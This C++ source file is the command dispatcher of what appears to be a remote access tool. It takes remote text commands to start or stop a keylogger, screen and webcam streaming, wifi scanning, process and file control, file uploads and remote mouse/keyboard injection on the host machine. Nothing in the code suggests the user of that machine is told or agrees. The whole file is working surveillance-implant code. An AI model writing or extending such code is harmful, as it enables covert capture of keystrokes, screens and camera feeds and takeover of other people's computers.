#include "core/dispatcher.hpp"
#include "core/session.hpp"
#include "core/pubsub_broker.hpp"
#include <iostream>

Dispatcher::Dispatcher(Session* session) : m_session(session), m_type(TYPE::NONE) {
    m_processes["keylog"]       = std::make_unique<KeyLogger>(m_session);
    m_processes["power"]        = std::make_unique<Power>(m_session);
    m_processes["stream"]       = std::make_unique<Stream>(m_session);
    m_processes["wifi"]         = std::make_unique<WifiScanner>(m_session);
    m_processes["sysinfo"]      = std::make_unique<SystemInfo>(m_session);
    m_processes["process"]      = std::make_unique<Process>(m_session);
    m_processes["file"]         = std::make_unique<File>(m_session);
    m_processes["mkcontrol"]    = std::make_unique<MKControl>(m_session);
}

Dispatcher::~Dispatcher() {
    cleanup();
}

void Dispatcher::handle_cmd(const std::string& cmd_str) {
    // Simple command parsing: "keylog start" or "keylog stop"
    std::istringstream ss(cmd_str);
    Command cmd;

    ss >> cmd.process_name;
    ss >> cmd.action;
    ss >> cmd.sub_action;

    // For file commands, get rest of line as single path argument (supports spaces)
    if (cmd.process_name == "file" && cmd.action == "run") {
        std::string rest;
        std::getline(ss >> std::ws, rest);
        
        if (cmd.sub_action == "upload") {
            // upload: "path size" - size is last token
            size_t last_space = rest.rfind(' ');
            if (last_space != std::string::npos) {
                cmd.args.push_back(rest.substr(0, last_space));  // path
                cmd.args.push_back(rest.substr(last_space + 1)); // size
            }
        } else if (!rest.empty()) {
            cmd.args.push_back(rest); // single path argument
        }
    } else {
        std::string arg;
        while (ss >> arg) cmd.args.push_back(arg);
    }
    
    // Debug output
    std::cout << "Received command: Process='" << cmd.process_name 
              << "' Action='" << cmd.action 
              << "' SubAction='" << cmd.sub_action;
    if (!cmd.args.empty()) {
        std::cout << "' Args=[";
        for (const auto& a : cmd.args) std::cout << a << " ";
        std::cout << "]";
    } else std::cout << "'";
    std::cout << std::endl;

    
    if (cmd.action == "start")      start(cmd.process_name, cmd.sub_action, cmd.args);
    else if (cmd.action == "stop")  stop(cmd.process_name, cmd.sub_action, cmd.args);
    else if (cmd.action == "run")   run(cmd.process_name, cmd.sub_action, cmd.args);
}
void Dispatcher::handle_binary(const boost::beast::flat_buffer& buffer) {
    if (m_type == TYPE::FILE_UPLOAD) {
        auto* file = static_cast<File*>(m_processes["file"].get());
        file->load_file(buffer);
        
        if (file->get_remaining_bytes() == 0) {
            m_type = TYPE::NONE;
            m_session->send_text((uint8_t*)"File upload completed\n", 22);
        }
    }
    else if (m_type == TYPE::MKCONTROL) {
        auto* mkcontrol = static_cast<MKControl*>(m_processes["mkcontrol"].get());
        const uint8_t* data = static_cast<const uint8_t*>(buffer.data().data());
        size_t size = buffer.size();
        mkcontrol->HandleInputEvent(data, size);
    }

}
void Dispatcher::start(const std::string& process_name, const std::string& sub_action, const std::vector<std::string>& args) {
    auto it = m_processes.find(process_name);

    if (it != m_processes.end()) {
        if (it->first == "keylog")              PubSubBroker::get_instance().subscribe("keylog", m_session);
        else if (it->first == "stream") {
            if (sub_action == "screen")         PubSubBroker::get_instance().subscribe("screen", m_session);
            else if (sub_action == "webcam")    PubSubBroker::get_instance().subscribe("webcam", m_session);
        }
        else if (it->first == "mkcontrol") {
            if (PubSubBroker::get_instance().subscriber_count("mkcontrol") == 1) {
                m_session->send_text((uint8_t*)"MKControl is busy\n", 17);
                return;
            }
            m_type = TYPE::MKCONTROL;
            PubSubBroker::get_instance().subscribe("mkcontrol", m_session);
        }

        int cnt = PubSubBroker::get_instance().subscriber_count(it->first);
        if (cnt > 1) return; // Already running for other subscribers

        m_threads[process_name] = std::thread([process = it->second.get(), sub_action, args]() {
            process->start(sub_action, args);
        });
    }
}
void Dispatcher::stop(const std::string& process_name, const std::string& sub_action, const std::vector<std::string>& args) {
    auto it = m_processes.find(process_name);
    if (it != m_processes.end()) {
        if (it->first == "keylog")              PubSubBroker::get_instance().unsubscribe("keylog", m_session);
        else if (it->first == "stream") {
            if (sub_action == "screen")         PubSubBroker::get_instance().unsubscribe("screen", m_session);
            else if (sub_action == "webcam")    PubSubBroker::get_instance().unsubscribe("webcam", m_session);
        }
        else if (it->first == "mkcontrol")      PubSubBroker::get_instance().unsubscribe("mkcontrol", m_session), m_type = TYPE::NONE;
        
        int cnt = PubSubBroker::get_instance().subscriber_count(it->first);
        if (cnt > 0) return; // Still has other subscribers
        
        it->second->stop(sub_action, args);

        auto thread_it = m_threads.find(process_name);
        if (thread_it != m_threads.end() && thread_it->second.joinable()) {
            thread_it->second.join();
            m_threads.erase(thread_it);
        }
    }
}
void Dispatcher::run(const std::string& process_name, const std::string& sub_action, const std::vector<std::string>& args) {
    auto it = m_processes.find(process_name);

    if (it != m_processes.end()) {
        if (it->first == "file" && sub_action == "upload")          m_type = TYPE::FILE_UPLOAD;
        it->second->run(sub_action, args);
    }
}
void Dispatcher::cleanup() {
    PubSubBroker::get_instance().unsubscribe("keylog", m_session);
    PubSubBroker::get_instance().unsubscribe("screen", m_session);
    PubSubBroker::get_instance().unsubscribe("webcam", m_session);
    PubSubBroker::get_instance().unsubscribe("mkcontrol", m_session);
    m_type = TYPE::NONE;

    // Stop all processes 
    for (auto& [name, process] : m_processes) {
        if (process) {
            process->stop("", {});
        }
    }
    
    // Join all threads
    for (auto& [name, thread] : m_threads) {
        if (thread.joinable()) {
            thread.join();
        }
    }
    m_threads.clear();
    m_processes.clear();
    
    std::cout << "Dispatcher cleaned up all processes and threads." << std::endl;
}